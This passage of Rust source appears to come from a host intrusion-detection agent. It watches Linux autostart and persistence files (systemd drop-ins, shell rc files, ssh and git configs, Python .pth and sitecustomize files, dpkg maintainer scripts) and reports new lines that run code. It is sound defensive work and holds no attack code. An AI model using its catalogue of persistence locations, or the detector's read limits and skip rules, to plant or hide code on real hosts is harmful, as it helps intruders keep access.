//! Files that run something by themselves, where `detect::fim` is not enough:
//! in the homes of users, who decide themselves what lies there and how much
//! of it, and in directories where only some lines matter, or that have more
//! directories below them.

use super::commands;
use super::places::{self, Places};
use super::{hooks, new_lines, Dirs};
use crate::detect::fim::{self, Watch};
use crate::detect::mask::Style;
use crate::util::clip;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::time::{Duration, Instant};
use tripvex_common::{sha256_hex, Finding, Severity};

/// Files looked at in one home. What is beyond them is named once.
const MAX_IN_HOME: usize = 200;
/// Names read from one directory, to pick those files from.
const MAX_LISTED: usize = 1000;
/// Steps on the way to the files of one home, with all links on it.
const MAX_STEPS: u32 = 4000;
/// Larger files are known by size and time only.
const MAX_FILE: u64 = 1 << 20;
/// So much of a home is read in one pass. The rest has its turn in the next.
const MAX_READ: u64 = 1 << 20;
/// Findings about one home in an hour, those worth a look and the others. A
/// user can make any number.
const MAX_TOLD: (u32, u32) = (30, 10);
/// Files that one of the patterns below may match.
const MAX_MATCHES: usize = 2000;
/// A change in a home is looked at this soon, and not more often.
const SOON: Duration = Duration::from_secs(10);
/// Changed this recently, a file may change again without a new time.
const TICK: u64 = 2;

/// What counts in a file.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
enum How {
    /// A shell reads it: little, unless there is an odd line in it.
    Shell,
    /// All of it.
    Whole,
    /// All of it, but most of it is little.
    DropIn,
    /// Only the lines that run something, and only new ones.
    Lines,
}

struct Place {
    path: &'static str,
    what: &'static str,
    how: How,
}

const fn place(path: &'static str, what: &'static str, how: How) -> Place {
    Place { path, what, how }
}

const DROP_IN: &str = "systemd drop-in";
const UNIT: &str = "user's own systemd unit";
const SSH: &str = "ssh configuration";
const GIT: &str = "git configuration";
const VIM: &str = "vim configuration";

/// Of the system, and of root. (What starts with /usr/lib/ is also looked for
/// in /lib/, where that is another directory.)
const SYSTEM: &[Place] = &[
    place("/etc/systemd/system/*.d/*.conf", DROP_IN, How::DropIn),
    place("/etc/systemd/user/*.d/*.conf", DROP_IN, How::DropIn),
    place("/run/systemd/system/*.d/*.conf", DROP_IN, How::DropIn),
    place("/usr/lib/systemd/system/*.d/*.conf", DROP_IN, How::DropIn),
    place("/usr/lib/systemd/user/*.d/*.conf", DROP_IN, How::DropIn),
    place(
        "/usr/local/lib/systemd/system/*.d/*.conf",
        DROP_IN,
        How::DropIn,
    ),
    place(
        "/usr/local/lib/systemd/user/*.d/*.conf",
        DROP_IN,
        How::DropIn,
    ),
    place(
        "/root/.config/systemd/user/*.d/*.conf",
        DROP_IN,
        How::DropIn,
    ),
    place(
        "/root/.local/share/systemd/user/*.d/*.conf",
        DROP_IN,
        How::DropIn,
    ),
    place(
        "/run/systemd/system/*",
        "systemd unit until the next boot",
        How::Whole,
    ),
    place(
        "/etc/systemd/system.conf",
        "systemd configuration",
        How::Lines,
    ),
    place(
        "/etc/systemd/system.conf.d/*.conf",
        "systemd configuration",
        How::Lines,
    ),
    place(
        "/etc/systemd/user.conf",
        "systemd configuration",
        How::Lines,
    ),
    place(
        "/etc/systemd/user.conf.d/*.conf",
        "systemd configuration",
        How::Lines,
    ),
    place(
        "/usr/lib/systemd/system.conf.d/*.conf",
        "systemd configuration",
        How::Lines,
    ),
    place("/run/udev/rules.d/*.rules", "device rule", How::Lines),
    place(
        "/usr/lib/modprobe.d/*.conf",
        "kernel module configuration",
        How::Lines,
    ),
    place(
        "/run/modprobe.d/*.conf",
        "kernel module configuration",
        How::Lines,
    ),
    place(
        "/usr/lib/modules-load.d/*.conf",
        "list of kernel modules to load",
        How::Lines,
    ),
    place(
        "/run/modules-load.d/*.conf",
        "list of kernel modules to load",
        How::Lines,
    ),
    place(
        "/usr/lib/tmpfiles.d/*.conf",
        "list of files created at boot",
        How::Lines,
    ),
    place(
        "/run/tmpfiles.d/*.conf",
        "list of files created at boot",
        How::Lines,
    ),
    place(
        "/etc/binfmt.d/*.conf",
        "list of program types and what runs them",
        How::Lines,
    ),
    place(
        "/usr/lib/binfmt.d/*.conf",
        "list of program types and what runs them",
        How::Lines,
    ),
    place("/etc/sysctl.conf", "kernel setting", How::Lines),
    place("/etc/sysctl.d/*.conf", "kernel setting", How::Lines),
    place("/usr/lib/sysctl.d/*.conf", "kernel setting", How::Lines),
    place("/run/sysctl.d/*.conf", "kernel setting", How::Lines),
    place("/etc/default/*", "configuration of a service", How::Lines),
    place("/etc/sysconfig/*", "configuration of a service", How::Lines),
    place("/etc/conf.d/*", "configuration of a service", How::Lines),
    place(
        "/etc/needrestart/needrestart.conf",
        "needrestart configuration",
        How::Lines,
    ),
    place(
        "/etc/needrestart/conf.d/*.conf",
        "needrestart configuration",
        How::Lines,
    ),
    place("/etc/ssh/ssh_config", SSH, How::Lines),
    place("/etc/ssh/ssh_config.d/*.conf", SSH, How::Lines),
    place("/root/.ssh/config", SSH, How::Lines),
    place("/root/.gitconfig", GIT, How::Lines),
    place("/root/.vimrc", VIM, How::Lines),
    place("/root/.config/git/config", GIT, How::Lines),
    place(
        "/root/.config/environment.d/*.conf",
        "root's environment file",
        How::Lines,
    ),
    place("/etc/perl/sitecustomize.pl", PERL, How::Whole),
    place(
        "/usr/local/share/perl5/*/sitecustomize.pl",
        PERL,
        How::Whole,
    ),
    place("/usr/local/share/perl/*/sitecustomize.pl", PERL, How::Whole),
    place("/usr/lib/python*/sitecustomize.py", PYTHON, How::Whole),
    place(
        "/root/.local/lib/python*/site-packages/*.pth",
        PTH,
        How::Lines,
    ),
    place(
        "/root/.local/lib/python*/site-packages/usercustomize.py",
        PYTHON,
        How::Whole,
    ),
];
const PERL: &str = "script that every perl runs first";
const PYTHON: &str = "script that every python runs first";
const PTH: &str = "file that every python reads first";
/// Where Python looks for the packages of everyone.
const PYTHONS: &[&str] = &[
    "/usr/lib/python*/dist-packages",
    "/usr/lib/python*/site-packages",
    "/usr/lib64/python*/site-packages",
    "/usr/local/lib/python*/dist-packages",
    "/usr/local/lib/python*/site-packages",
    "/usr/local/lib64/python*/site-packages",
];

/// Of each user, below the home.
const HOME: &[Place] = &[
    place(".config/systemd/user/*", UNIT, How::Whole),
    place(".config/systemd/user/*.d/*.conf", DROP_IN, How::DropIn),
    place(".local/share/systemd/user/*", UNIT, How::Whole),
    place(".local/share/systemd/user/*.d/*.conf", DROP_IN, How::DropIn),
    place(".bashrc.d/*", hooks::USERS, How::Shell),
    place(".config/fish/conf.d/*.fish", hooks::USERS, How::Shell),
    place(
        ".config/environment.d/*.conf",
        "user's environment file",
        How::Lines,
    ),
    place(".ssh/config", SSH, How::Lines),
    place(".gitconfig", GIT, How::Lines),
    place(".config/git/config", GIT, How::Lines),
    place(".vimrc", VIM, How::Lines),
];

/// All of them, the single files first.
fn home_places() -> Vec<Place> {
    let shell = hooks::DOTFILES
        .iter()
        .map(|f| place(f, hooks::USERS, How::Shell));
    let mut all: Vec<Place> = shell.collect();
    all.extend(HOME.iter().map(|p| place(p.path, p.what, p.how)));
    all.sort_by_key(|p| p.path.contains('*'));
    all
}

fn system_places() -> Vec<Place> {
    SYSTEM
        .iter()
        .map(|p| place(p.path, p.what, p.how))
        .collect()
}

/// What was there: for each home (and the system, as "") the files, and for
/// each file its content, mode and owner, and the lines that matter.
#[derive(Serialize, Deserialize, Default, Clone, Debug)]
#[serde(transparent)]
pub struct Seen(BTreeMap<String, BTreeMap<String, String>>);

/// `<sha256>|m=<mode>|u=<uid>|g=<gid>|l=<line>.<line>`
fn without_lines(print: &str) -> &str {
    print.split("|l=").next().unwrap_or(print)
}

/// Was the content read, so that it is known which lines matter in it?
fn was_read(print: &str) -> bool {
    let sum = print.split('|').next().unwrap_or("");
    sum.len() == 64 && sum.bytes().all(|b| b.is_ascii_hexdigit())
}

fn line_ids(print: &str) -> BTreeSet<&str> {
    let ids = print.split_once("|l=").map_or("", |(_, l)| l);
    ids.split('.').filter(|i| !i.is_empty()).collect()
}

fn line_id(line: &str) -> String {
    let line: Vec<&str> = line.split_whitespace().collect();
    sha256_hex(line.join(" ").as_bytes())[..8].to_string()
}

/// So many lines of one file are told apart. The rest counts as one.
const MAX_LINES: usize = 40;

fn lines_print(lines: &[String]) -> String {
    let mut ids: Vec<String> = lines.iter().take(MAX_LINES).map(|l| line_id(l)).collect();
    if let Some(rest) = lines.get(MAX_LINES..).filter(|r| !r.is_empty()) {
        ids.push(line_id(&rest.join("\n")));
    }
    if ids.is_empty() {
        return String::new();
    }
    format!("|l={}", ids.join("."))
}

fn lines_that_matter(how: How, path: &str, text: &str) -> Vec<String> {
    match how {
        How::Whole => Vec::new(),
        How::Shell => commands::odd_lines(text)
            .into_iter()
            .map(|(l, _)| l)
            .collect(),
        How::DropIn | How::Lines => commands::commands(path, text).unwrap_or_default(),
    }
}

/// A file that was looked at, for as long as nothing about it changes.
struct Known {
    size: u64,
    mtime: (i64, i64),
    ctime: (i64, i64),
    print: String,
}

/// (device, inode, the pattern it is looked at for)
type Id = (u64, u64, &'static str);

fn id(m: &std::fs::Metadata, place: &Place) -> (Id, (i64, i64), (i64, i64)) {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        (
            (m.dev(), m.ino(), place.path),
            (m.mtime(), m.mtime_nsec()),
            (m.ctime(), m.ctime_nsec()),
        )
    }
    #[cfg(not(unix))]
    {
        let _ = m;
        ((0, 0, place.path), (0, 0), (0, 0))
    }
}

fn owner(m: &std::fs::Metadata) -> String {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        format!("|m={:o}|u={}|g={}", m.mode(), m.uid(), m.gid())
    }
    #[cfg(not(unix))]
    {
        let _ = m;
        String::new()
    }
}

/// One file as it is now.
struct Look {
    print: String,
    /// All that can be said without reading it.
    size: String,
    /// Read just now, so it need not be read again.
    text: Option<String>,
}

/// Files that were looked at, so that each is read once and not in every pass.
#[derive(Default)]
struct Reader {
    known: HashMap<Id, Known>,
    /// Those of this pass.
    used: HashMap<Id, Known>,
    /// What may still be read, in this home.
    left: u64,
}

/// It leads to /dev/null.
const NOTHING: &str = "null";
/// Seen by the first look, but not read yet: what is in it is learned later.
const LATER: &str = "later";
/// A file that had no turn for so many passes is known by size and time.
const MAX_WAIT: u32 = 3;

impl Reader {
    /// `real`: where the file really is. `name`: what it is known as.
    /// `Ok(None)`: it can't be read. `Err`: it has to wait.
    fn look(&mut self, real: &Path, name: &str, place: &Place) -> Result<Option<Look>, Look> {
        let Ok(m) = places::stat(real) else {
            return Ok(None);
        };
        let size = format!("big:{}:{}{}", m.len(), id(&m, place).1 .0, owner(&m));
        let look = |print, text| Look {
            print,
            size: size.clone(),
            text,
        };
        let alone = |print: String| Ok(Some(look(print, None)));
        if !m.is_file() {
            return alone(
                if real == Path::new("/dev/null") {
                    NOTHING
                } else {
                    "special"
                }
                .into(),
            );
        }
        let (id, mtime, ctime) = id(&m, place);
        if m.len() > MAX_FILE {
            return alone(size.clone());
        }
        let same = |k: &Known| (k.size, k.mtime, k.ctime) == (m.len(), mtime, ctime);
        if let Some(k) = self.used.get(&id).filter(|k| same(k)) {
            return alone(k.print.clone());
        }
        if let Some(k) = self.known.remove(&id).filter(same) {
            let print = k.print.clone();
            self.used.insert(id, k);
            return alone(print);
        }
        // (One file is always read, whatever its size.)
        if self.left < m.len() && self.left < MAX_READ {
            return Err(look(size.clone(), None));
        }
        self.left = self.left.saturating_sub(m.len().max(4096));
        let Some(b) = places::read(real, MAX_FILE) else {
            return Ok(None);
        };
        let text = commands::text_of(&b);
        let lines = lines_that_matter(place.how, name, &text);
        let print = format!("{}{}{}", sha256_hex(&b), owner(&m), lines_print(&lines));
        if ctime.0.max(0) as u64 + TICK <= tripvex_common::now() {
            self.used.insert(
                id,
                Known {
                    size: m.len(),
                    mtime,
                    ctime,
                    print: print.clone(),
                },
            );
        }
        Ok(Some(look(print, Some(text))))
    }

    /// The pass is over: forget what was not there any more.
    fn done(&mut self) {
        self.known = std::mem::take(&mut self.used);
    }
}

/// `*.conf`, `python*`
fn fits(pattern: &str, name: &str) -> bool {
    match pattern.split_once('*') {
        None => pattern == name,
        // (What is hidden, nobody reads.)
        Some((start, end)) => {
            name.len() > start.len() + end.len()
                && name.starts_with(start)
                && name.ends_with(end)
                && !name.starts_with('.')
        }
    }
}

/// The files below `root` that a pattern stands for, and whether that is all.
fn matching(root: &Path, pattern: &str, places: &Places) -> (Vec<PathBuf>, bool) {
    let mut at = vec![root.to_path_buf()];
    let mut all = true;
    for part in pattern.split('/').filter(|p| !p.is_empty()) {
        if !part.contains('*') {
            at.iter_mut().for_each(|p| p.push(part));
            continue;
        }
        let mut next = Vec::new();
        for dir in at.iter().filter(|d| places.near(root, d)) {
            let Ok(list) = std::fs::read_dir(dir) else {
                continue;
            };
            let from = next.len();
            for (n, e) in list.flatten().enumerate() {
                if n >= 5 * MAX_LISTED || next.len() >= MAX_MATCHES {
                    all = false;
                    break;
                }
                if fits(part, &e.file_name().to_string_lossy()) {
                    next.push(e.path());
                }
            }
            next[from..].sort();
        }
        at = next;
    }
    (at, all)
}

/// Units that systemd and others make while the host runs, for sessions and
/// containers.
fn made_at_run_time(path: &str, text: impl Fn() -> String) -> bool {
    let Some(rest) = path.strip_prefix("/run/systemd/system/") else {
        return false;
    };
    let unit = rest.split('/').next().unwrap_or(rest);
    let unit = unit.strip_suffix(".d").unwrap_or(unit);
    unit.ends_with(".scope")
        || unit.ends_with(".slice")
        || unit.starts_with("run-")
        || unit.starts_with("netplan-")
        || rest.ends_with("/10-netplan.conf")
        || text()
            .lines()
            .take(5)
            .any(|l| l.starts_with("# Transient stub"))
}

/// Did `pip` put this file there, by its own record?
fn installed_by_pip(file: &Path) -> bool {
    let (Some(dir), Some(name)) = (file.parent(), file.file_name()) else {
        return false;
    };
    let line = format!("{},", name.to_string_lossy());
    let Ok(list) = places::list(dir) else {
        return false;
    };
    list.flatten()
        .take(5 * MAX_LISTED)
        .filter(|e| e.file_name().to_string_lossy().ends_with(".dist-info"))
        .take(500)
        .filter_map(|e| places::read(&e.path().join("RECORD"), MAX_FILE))
        .any(|b| {
            String::from_utf8_lossy(&b)
                .lines()
                .any(|l| l.starts_with(&line))
        })
}

/// What a change to a file is worth.
struct Change<'a> {
    place: &'a Place,
    path: &'a str,
    old: Option<&'a str>,
    new: Option<&'a str>,
    /// Is it a user's, and not root's or everybody's?
    users: bool,
    /// It leads to a file that only root can change.
    systems: bool,
    /// Where the file is, past all links. (Not if it lies outside.)
    real: Option<&'a Path>,
}

impl Change<'_> {
    /// `text`: what is in the file. (Read again if need be.)
    fn judge(&self, text: impl Fn() -> Option<String>) -> Option<Finding> {
        const ABSENT: &str = "absent";
        let (old, new) = (self.old.unwrap_or(ABSENT), self.new.unwrap_or(ABSENT));
        if without_lines(old) == without_lines(new) || old == LATER {
            return None;
        }
        let how = self.place.how;
        let nothing = self.new.is_none() || new == NOTHING || new.starts_with("link:");
        // The lines that were not in it before.
        let before = line_ids(old);
        let fresh: BTreeSet<&str> = line_ids(new).difference(&before).copied().collect();
        let mut lines = Vec::new();
        if !fresh.is_empty() {
            lines = lines_that_matter(how, self.path, &text().unwrap_or_default());
            let more = lines.len() > MAX_LINES
                && fresh.contains(&*line_id(&lines[MAX_LINES..].join("\n")));
            let mut n = 0;
            lines.retain(|l| {
                n += 1;
                fresh.contains(&*line_id(l)) || more && n > MAX_LINES
            });
        }
        if how == How::Lines && fresh.is_empty() && (nothing || was_read(new)) {
            return None;
        }
        let odd = lines.iter().find_map(|l| commands::odd_command(l));
        let proxy = !lines.is_empty() && lines.iter().all(|l| commands::usual_proxy(l));
        let severity = match how {
            _ if nothing => Severity::Low,
            How::Whole if self.users && self.systems => Severity::Low,
            How::Whole => Severity::Medium,
            How::Shell | How::DropIn if fresh.is_empty() => Severity::Low,
            How::Shell | How::DropIn => Severity::Medium,
            _ if odd.is_some() => Severity::Medium,
            // Of a user, or a jump host the way everybody has one.
            How::Lines if self.users || proxy || fresh.is_empty() => Severity::Low,
            How::Lines => Severity::Medium,
        };
        let watch = Watch {
            path: self.path.into(),
            rule: if how == How::Shell {
                hooks::PROFILE_RULE
            } else {
                hooks::RULE
            },
            severity,
            what: self.place.what,
        };
        // (`stat` goes through no link: it can lead to where nobody answers.
        // The file has changed, or the link to it.)
        let at = [Some(Path::new(self.path)), self.real]
            .into_iter()
            .flatten();
        let at = at.filter(|_| self.new.is_some());
        let at = at
            .filter_map(|p| fim::changed(&places::stat(p).ok()?))
            .max();
        let (was, is) = (without_lines(old), without_lines(new));
        let mut f = fim::finding_at(&watch, self.path, was, is, at);
        if new == NOTHING {
            f.detail = hooks::RUNS_NOTHING.into();
        } else if how == How::Lines && !fresh.is_empty() {
            f.title = format!(
                "{} has a new line that runs something: {}",
                self.place.what, self.path
            );
            f.detail = format!(
                "The {} at {} has a new line that starts a program or loads code. Intruders use this to come back, and ordinary tools use it too: check who added it.",
                self.place.what, self.path
            );
        }
        let why = match how {
            // (It takes the lines after it to tell.)
            How::Shell if !fresh.is_empty() => Some(
                lines
                    .iter()
                    .find_map(|l| commands::suspicious(l))
                    .unwrap_or("it puts something else in the place of a command"),
            ),
            _ => odd,
        };
        if let Some(why) = why {
            f.detail = format!("{} Look at this one: {}.", f.detail, why);
        }
        if !lines.is_empty() {
            let style = match how {
                // (PAM reads that one, line by line.)
                How::Shell if !self.path.ends_with("/.pam_environment") => Style::Shell,
                _ => Style::Plain,
            };
            f = f.ev("lines_added", lines.len().to_string());
            // The odd ones first: others must not push them off the end.
            let odd = |l: &String| match how {
                How::Shell => commands::suspicious(l).is_some(),
                _ => commands::odd_command(l).is_some(),
            };
            lines.sort_by_cached_key(|l| !odd(l));
            f.changed_lines = new_lines(&lines, style);
        }
        Some(f)
    }
}

/// The homes whose files are looked at here, and what the kernel reported.
#[derive(Default)]
struct Watched {
    /// Directory -> the home it is in, and the names that count here.
    dirs: BTreeMap<PathBuf, (PathBuf, Option<BTreeSet<String>>)>,
    /// Those in homes where others have files too, with their names.
    others: BTreeMap<PathBuf, Option<BTreeSet<String>>>,
    changed: BTreeSet<PathBuf>,
    /// When a change in a home brought its pass forward last, and whether
    /// there was one since.
    early: Option<Instant>,
    waiting: bool,
}

static WATCHED: Mutex<Option<Watched>> = Mutex::new(None);

/// The kernel reports a change of `name` in `dir`. Is that in a user's home,
/// and no reason to look at all files right now? Users could keep the agent
/// busy all day long.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub fn changed_at_home(dir: &Path, name: &str) -> bool {
    let mut w = WATCHED.lock().unwrap_or_else(|e| e.into_inner());
    w.as_mut().is_some_and(|w| w.has(dir, name))
}

/// Was there such a change, and is it time for it now?
pub fn waited_long_enough() -> bool {
    let mut w = WATCHED.lock().unwrap_or_else(|e| e.into_inner());
    let Some(w) = w.as_mut() else {
        return false;
    };
    let now = w.waiting && w.early.is_none_or(|t| t.elapsed() >= SOON);
    if now {
        w.waiting = false;
        w.early = Some(Instant::now());
    }
    now
}

impl Watched {
    fn has(&mut self, dir: &Path, name: &str) -> bool {
        // (No name: the directory itself.)
        let counts = |names: &Option<BTreeSet<String>>| {
            name.is_empty() || names.as_ref().is_none_or(|n| n.contains(name))
        };
        let ours = self.dirs.get(dir).filter(|(_, n)| counts(n));
        self.changed.extend(ours.map(|(home, _)| home.clone()));
        if !self.others.get(dir).is_some_and(counts) {
            return ours.is_some();
        }
        if self.early.is_some_and(|t| t.elapsed() < SOON) {
            self.waiting = true;
            return true;
        }
        self.early = Some(Instant::now());
        false
    }

    /// `name`: the only one that counts. (More can be added.)
    fn add(&mut self, dir: &Path, home: &Path, name: Option<&str>) {
        let entry = self.dirs.entry(dir.to_path_buf());
        let (_, names) = entry.or_insert_with(|| (home.to_path_buf(), Some(BTreeSet::new())));
        match (name, &mut *names) {
            (Some(n), Some(have)) => {
                have.insert(n.to_string());
            }
            (Some(_), None) => {}
            (None, _) => *names = None,
        }
    }
}

#[derive(Default)]
pub struct Startup {
    reader: Reader,
    homes_at: Option<Instant>,
    /// When all of them were looked at.
    all_at: Option<Instant>,
    /// Files that were left for the next pass, by home, and how often.
    late: BTreeMap<String, BTreeMap<String, u32>>,
    /// Findings of the last hour, by home, the low ones apart.
    told: HashMap<(String, bool), (Instant, u32)>,
    system: Reader,
    system_seen: bool,
    scripts_at: Option<(Instant, u64)>,
    scripts_due: bool,
    /// What is remembered is not what it was.
    pub changed: bool,
}

/// Which of the two rules are on.
#[derive(Clone, Copy, Debug)]
pub struct On {
    pub hooks: bool,
    pub shell: bool,
}

impl On {
    pub fn any(self) -> bool {
        self.hooks || self.shell
    }

    fn wants(self, how: How) -> bool {
        if how == How::Shell {
            self.shell
        } else {
            self.hooks
        }
    }
}

impl Startup {
    /// The files of the system and of root. `None` in `seen`: this is the
    /// first look ever, which only learns.
    pub fn system(
        &mut self,
        root: &Path,
        places: &Places,
        seen: &mut Option<Seen>,
    ) -> Vec<Finding> {
        let learn = !seen.as_ref().is_some_and(|s| s.0.contains_key(""));
        let seen = seen.get_or_insert_with(Seen::default);
        let was = seen.0.get("").cloned().unwrap_or_default();
        let mut out = Vec::new();
        let mut is = BTreeMap::new();
        let first = !std::mem::replace(&mut self.system_seen, true);
        let mut all_places = system_places();
        for d in PYTHONS {
            // (Their own strings, for as long as the agent runs: once.)
            all_places.extend(python_places(d));
        }
        for p in &all_places {
            let mut patterns = vec![p.path.to_string()];
            if let Some(rest) = p.path.strip_prefix("/usr/lib/") {
                if !root.join("lib").is_symlink() {
                    patterns.push(format!("/lib/{}", rest));
                }
            }
            for pattern in patterns {
                let (files, all) = matching(root, &pattern, places);
                let mut here = BTreeSet::new();
                for file in files {
                    let Ok(m) = std::fs::symlink_metadata(&file) else {
                        continue;
                    };
                    let name = format!(
                        "/{}",
                        file.strip_prefix(root).unwrap_or(&file).to_string_lossy()
                    );
                    if m.is_dir() || hooks::leftover(&name) {
                        continue;
                    }
                    here.insert(name.clone());
                    let Some(real) = places.real(root, &file).filter(|r| !r.is_dir()) else {
                        continue;
                    };
                    self.system.left = MAX_READ;
                    let look = self.system.look(&real, &name, p).ok().flatten();
                    let old = was.get(&name).cloned();
                    let Some(look) = look else {
                        is.extend(old.map(|o| (name, o)));
                        continue;
                    };
                    let new_boot = first && name.starts_with("/run/");
                    if !learn && !new_boot {
                        let text = || {
                            look.text.clone().or_else(|| {
                                Some(commands::text_of(&places::read(&real, MAX_FILE)?))
                            })
                        };
                        let c = Change {
                            place: p,
                            path: &name,
                            old: old.as_deref(),
                            new: Some(&look.print),
                            users: false,
                            systems: true,
                            real: Some(&real),
                        };
                        let f = c.judge(text);
                        let f =
                            f.filter(|_| !made_at_run_time(&name, || text().unwrap_or_default()));
                        out.extend(f.map(|mut f| {
                            if name.ends_with(".pth") && installed_by_pip(&real) {
                                f.severity = f.severity.min(Severity::Low);
                                f.detail += " It came with a Python package that pip installed.";
                            }
                            f
                        }));
                    }
                    is.insert(name, look.print);
                }
                // What is gone. (Below /run that is what a new boot does.)
                let gone = |n: &str| path_fits(&pattern, n) && !here.contains(n);
                for (name, old) in was.iter().filter(|(n, _)| gone(n)) {
                    if !all {
                        is.insert(name.clone(), old.clone());
                    } else if !learn && !name.starts_with("/run/") {
                        let c = Change {
                            place: p,
                            path: name,
                            old: Some(old),
                            new: None,
                            users: false,
                            systems: true,
                            real: None,
                        };
                        out.extend(c.judge(|| None));
                    }
                }
            }
        }
        self.system.done();
        self.changed |= learn || is != was;
        seen.0.insert(String::new(), is);
        out
    }

    /// The scripts that Debian's package manager keeps, and runs when it
    /// updates or removes the package. Only it changes them, together with
    /// the package's list of files.
    pub fn package_scripts(&mut self, root: &Path) -> Vec<Finding> {
        const EVERY: Duration = Duration::from_secs(300);
        let now = tripvex_common::now();
        let due = std::mem::take(&mut self.scripts_due);
        if !due && self.scripts_at.is_some_and(|(t, _)| t.elapsed() < EVERY) {
            return Vec::new();
        }
        let since = self
            .scripts_at
            .replace((Instant::now(), now))
            .map(|(_, t)| t);
        let Some(since) = since else {
            return Vec::new();
        };
        let Ok(list) = std::fs::read_dir(root.join("var/lib/dpkg/info")) else {
            return Vec::new();
        };
        let changed = |p: &Path| {
            let m = std::fs::metadata(p).ok()?;
            Some(id(&m, &SYSTEM[0]).2 .0.max(0) as u64)
        };
        let mut out = Vec::new();
        for e in list.flatten().take(200_000) {
            let p = e.path();
            let kind = p.extension().unwrap_or_default().to_string_lossy();
            if !["preinst", "postinst", "prerm", "postrm"].contains(&&*kind) {
                continue;
            }
            let Some(at) = changed(&p).filter(|t| *t + 1 >= since) else {
                continue;
            };
            if by_hand(at, changed(&p.with_extension("list"))) && out.len() < 20 {
                let name = p.to_string_lossy().into_owned();
                out.push(
                    Finding::new(hooks::RULE, Severity::Medium, format!("script of a package changed: {}", name))
                        .key(format!("{}|{}", name, at))
                        .detail(format!("{} was changed at {}, and not by the package manager: that writes it together with the list of the package's files. It runs as root when the package is updated or removed.", name, crate::util::timestamp(at)))
                        .ev("path", &name)
                        .ev("change", "modified"),
                );
            }
        }
        out
    }

    /// The files of users, in these homes. Called in every pass of the agent.
    pub fn look_at_everything(&mut self) {
        self.all_at = None;
        self.scripts_due = true;
    }

    pub fn homes(
        &mut self,
        on: On,
        homes: impl FnOnce() -> Vec<PathBuf>,
        every: Duration,
        seen: &mut Option<Seen>,
    ) -> Vec<Finding> {
        let all = self.all_at.is_none_or(|t| t.elapsed() >= every);
        if !all && self.homes_at.is_some_and(|t| t.elapsed() < SOON) {
            return Vec::new();
        }
        let changed = {
            let mut w = WATCHED.lock().unwrap_or_else(|e| e.into_inner());
            w.as_mut().map(|w| std::mem::take(&mut w.changed))
        }
        .unwrap_or_default();
        if !all && changed.is_empty() && self.late.is_empty() {
            return Vec::new();
        }
        let places = Places::now();
        let mut look_at = homes();
        let s = seen.get_or_insert_with(Seen::default);
        // The first look at homes only learns.
        let learn = !s.0.contains_key(LEARNED);
        self.homes_at = Some(Instant::now());
        if all {
            self.all_at = self.homes_at;
            s.0.entry(LEARNED.into()).or_default();
            // Accounts that were removed. (Or homes that are not mounted now:
            // those are kept as long as there is room.)
            if s.0.len() > 2 * MAX_MATCHES {
                let there: BTreeSet<String> =
                    look_at.iter().map(|h| h.to_string_lossy().into()).collect();
                s.0.retain(|h, _| h.is_empty() || h == LEARNED || there.contains(h));
            }
        } else {
            // Not later than otherwise, but not all of them now.
            look_at
                .retain(|h| changed.contains(h) || self.late.contains_key(&*h.to_string_lossy()));
        }
        let mut out = Vec::new();
        for home in look_at {
            out.extend(self.home(on, &home, &places, s, learn));
        }
        if all {
            self.reader.done();
        } else {
            // Those of the homes that were not looked at stay.
            let used = std::mem::take(&mut self.reader.used);
            self.reader.known.extend(used);
        }
        self.told
            .retain(|_, (t, _)| t.elapsed() < Duration::from_secs(3600));
        out
    }

    fn home(
        &mut self,
        on: On,
        home: &Path,
        places: &Places,
        seen: &mut Seen,
        learn: bool,
    ) -> Vec<Finding> {
        let key = home.to_string_lossy().into_owned();
        let Some(found) = in_home(home, places, on) else {
            // Not there, or not mounted now: that is no deletion.
            return Vec::new();
        };
        // (A home that comes later is new, and so is what lies in it.)
        let was = seen.0.get(&key).cloned().unwrap_or_default();
        if found.files.is_empty() && !was.is_empty() {
            // All at once: it is encrypted or on another disk, and its user
            // has logged out.
            return Vec::new();
        }
        let mut is: BTreeMap<String, String> = BTreeMap::new();
        let mut out = Vec::new();
        self.reader.left = MAX_READ;
        let waiting = self.late.remove(&key).unwrap_or_default();
        let mut files: Vec<&Entry> = found.files.iter().collect();
        // (The small ones first: they are what is worth reading.)
        files.sort_by_key(|e| e.size);
        let mut late = BTreeMap::new();
        let again = std::cell::Cell::new(0);
        for e in files {
            let path = format!("{}/{}", key.trim_end_matches('/'), e.name);
            let old = was.get(&e.name);
            let look = match &e.real {
                // It leads out of the home: what is there is not read.
                Err(outside) => Some(Look {
                    print: outside.clone(),
                    size: String::new(),
                    text: None,
                }),
                Ok(real) => self
                    .reader
                    .look(real, &path, e.place)
                    .unwrap_or_else(|by_size| {
                        let n = waiting.get(&e.name).unwrap_or(&0) + 1;
                        late.insert(e.name.clone(), n);
                        (n > MAX_WAIT && old != Some(&LATER.to_string())).then_some(by_size)
                    }),
            };
            let Some(look) = look else {
                let old = old.cloned().or(learn.then(|| LATER.to_string()));
                is.extend(old.map(|o| (e.name.clone(), o)));
                continue;
            };
            // (Now it is read, and still the one that was reported.)
            let same = old == Some(&look.size);
            if !learn && !same {
                // (Only a few are read twice: those with several names.)
                let text = || {
                    look.text.clone().or_else(|| {
                        let real = e.real.as_ref().ok()?;
                        again.set(again.get() + 1);
                        let b = (again.get() <= 5).then(|| places::read(real, MAX_FILE))?;
                        Some(commands::text_of(&b?))
                    })
                };
                let real = e.real.as_ref();
                let c = Change {
                    place: e.place,
                    path: &path,
                    old: old.map(String::as_str),
                    new: Some(&look.print),
                    users: true,
                    systems: real.is_ok_and(|r| SHARED.iter().any(|d| r.starts_with(d))),
                    real: real.ok().map(|r| r.as_path()),
                };
                // A home that was just made has the files every home starts
                // with.
                let usual = || {
                    e.place.how == How::Shell
                        && old.is_none()
                        && places::read_system(&Path::new("/etc/skel").join(&e.name), MAX_FILE)
                            .is_some_and(|b| look.print.starts_with(&sha256_hex(&b)))
                };
                out.extend(c.judge(text).filter(|_| !usual()));
            }
            is.insert(e.name.clone(), look.print);
        }
        if !late.is_empty() {
            self.late.insert(key.clone(), late);
        }
        for (name, old) in &was {
            if is.contains_key(name) || name == MORE {
                continue;
            }
            let place = found.places.iter().find(|p| path_fits(p.path, name));
            if found.more || place.is_some_and(|p| !on.wants(p.how)) {
                is.insert(name.clone(), old.clone());
                continue;
            }
